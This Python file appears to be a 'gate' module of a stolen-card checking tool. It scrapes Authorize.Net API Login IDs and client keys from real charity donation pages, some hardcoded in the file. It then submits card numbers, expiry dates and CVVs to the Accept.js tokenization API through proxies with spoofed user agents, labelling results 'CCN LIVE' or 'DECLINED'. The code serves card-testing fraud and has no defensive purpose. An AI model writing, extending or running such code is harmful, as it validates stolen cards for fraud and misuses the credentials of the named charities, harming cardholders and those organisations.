"""
Authorize.Net Payment Gateway - Auth Check
Uses Authorize.Net Accept.js for card tokenization

API Flow:
1. Find merchant using Authorize.Net Accept.js
2. Extract API Login ID and Client Key
3. Create payment nonce via Accept.js API
4. Verify card response
"""

import requests
import re
import json
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Authorize.Net API endpoints
AUTHNET_ACCEPT_URL = "https://api.authorize.net/xml/v1/request.api"
AUTHNET_SANDBOX_URL = "https://apitest.authorize.net/xml/v1/request.api"

# Known merchants using Authorize.Net
MERCHANT_SITES = [
    "https://www.bellalliance.ca/payments/general/",
    "https://app-hsfdonation.heartandstroke.ca/",
    "https://www.kiva.org/donate/supportus",
    "https://donate.directrelief.org/",
    "https://www.theadventureproject.org/donate",
    "https://www.mariecurie.org.uk/donate",
    "https://secure.alleycat.org/",
]

# API Login IDs discovered from merchants (need client keys for Accept.js)
AUTHNET_LOGIN_IDS = {
    "bellalliance.ca": "170065393189",
    "heartandstroke.ca": "11106084158",
    "kiva.org": "153121360046",
    "directrelief.org": "133656382780",
    "adventureproject.org": "106220257389",
    "mariecurie.org.uk": "175923295391",
    "alleycat.org": "838186188435",
}


def _find_authnet_credentials(html: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Extract Authorize.Net API Login ID and Client Key from page
    Returns (api_login_id, client_key)
    """
    api_login_id = None
    client_key = None
    
    # API Login ID patterns
    login_patterns = [
        r'apiLoginID["\s:=\']+["\']?([A-Za-z0-9]+)',
        r'"loginID"\s*:\s*"([^"]+)"',
        r'data-api-login-id="([^"]+)"',
        r'AcceptUI.*?data-apiLoginID="([^"]+)"',
    ]
    
    for pattern in login_patterns:
        match = re.search(pattern, html, re.I)
        if match:
            api_login_id = match.group(1)
            break
    
    # Client Key patterns
    key_patterns = [
        r'clientKey["\s:=\']+["\']?([A-Za-z0-9]+)',
        r'"publicClientKey"\s*:\s*"([^"]+)"',
        r'data-clientKey="([^"]+)"',
    ]
    
    for pattern in key_patterns:
        match = re.search(pattern, html, re.I)
        if match:
            client_key = match.group(1)
            break
    
    return api_login_id, client_key


def _create_payment_nonce(session: requests.Session, api_login_id: str, client_key: str,
                          card_num: str, card_mon: str, card_yer: str,
                          card_cvc: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Create payment nonce via Authorize.Net Accept API
    Returns (nonce, error)
    """
    
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    # Accept.js API request format
    payload = {
        "securePaymentContainerRequest": {
            "merchantAuthentication": {
                "name": api_login_id,
                "clientKey": client_key
            },
            "data": {
                "type": "TOKEN",
                "id": f"req_{random.randint(100000, 999999)}",
                "token": {
                    "cardNumber": card_num,
                    "expirationDate": f"{card_mon}{year[-2:]}",
                    "cardCode": card_cvc
                }
            }
        }
    }
    
    headers = {
        'Content-Type': 'application/json',
        'Accept': 'application/json',
    }
    
    try:
        r = session.post(AUTHNET_ACCEPT_URL, json=payload, headers=headers, timeout=20)
        
        if r.status_code == 200:
            data = r.json()
            
            # Check for errors
            if 'messages' in data:
                result_code = data['messages'].get('resultCode', '')
                if result_code == 'Error':
                    messages = data['messages'].get('message', [])
                    if messages:
                        error = messages[0]
                        code = error.get('code', '')
                        text = error.get('text', '')
                        
                        if 'E00027' in code:  # Transaction declined
                            return None, "DECLINED"
                        if 'CCV' in text.upper() or 'CVV' in text.upper():
                            return None, "CVV_MISMATCH"
                        if 'expired' in text.lower():
                            return None, "EXPIRED"
                        if 'invalid' in text.lower() and 'number' in text.lower():
                            return None, "INVALID_NUMBER"
                        
                        return None, f"{code}: {text[:30]}"
            
            # Get the nonce
            opaque_data = data.get('opaqueData', {})
            nonce = opaque_data.get('dataValue')
            if nonce:
                return nonce, None
                
        return None, f"HTTP {r.status_code}"
        
    except Exception as e:
        return None, str(e)[:40]


def _submit_payment_authnet(session: requests.Session, merchant_url: str, 
                            nonce: str, amount: str = "1.00") -> Tuple[str, bool]:
    """
    Submit payment to merchant using the nonce
    Returns (result, success)
    """
    # This would be customized per merchant
    # Most WordPress sites use WooCommerce or similar
    return ("Not implemented", False)


def authorizenet_auth_check(card_num: str, card_mon: str, card_yer: str, 
                            card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Authorize.Net Accept.js
    
    NOTE: Accept.js requires both API Login ID AND Public Client Key.
    We currently only have API Login IDs scraped. Full functionality requires
    scraping the client keys from the actual payment forms.
    
    Returns: (status_message, success)
    """
    from gates.utilities import parse_proxy
    
    session = requests.Session()
    if proxy:
        proxies = parse_proxy(proxy)
        if proxies:
            session.proxies = proxies
    
    ua = generate_user_agent()
    fake = Faker()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    # Try each merchant site to find credentials dynamically
    for site_url in MERCHANT_SITES:
        try:
            # Get the page
            r = session.get(site_url, headers=headers, timeout=15, verify=False)
            if r.status_code != 200:
                continue
            
            # Find credentials from page
            api_login_id, client_key = _find_authnet_credentials(r.text)
            if not api_login_id or not client_key:
                continue
            
            # Create payment nonce
            nonce, error = _create_payment_nonce(
                session, api_login_id, client_key,
                card_num, card_mon, card_yer, card_cvc
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch (Authorize.Net)", True)
                elif error == "EXPIRED":
                    return ("DECLINED ❌ Expired Card", True)
                elif error == "INVALID_NUMBER":
                    return ("DECLINED ❌ Invalid Card Number", True)
                elif error == "DECLINED":
                    return ("DECLINED ❌ Card Declined", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if nonce:
                return (f"APPROVED ✅ Nonce Created (Authorize.Net)", True)
                
        except requests.exceptions.Timeout:
            continue
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No Authorize.Net merchant accessible", False)


def health_check() -> bool:
    """Quick health check"""
    try:
        r = requests.get("https://accept.authorize.net/payment/payment", timeout=5)
        return r.status_code < 500
    except:
        return False
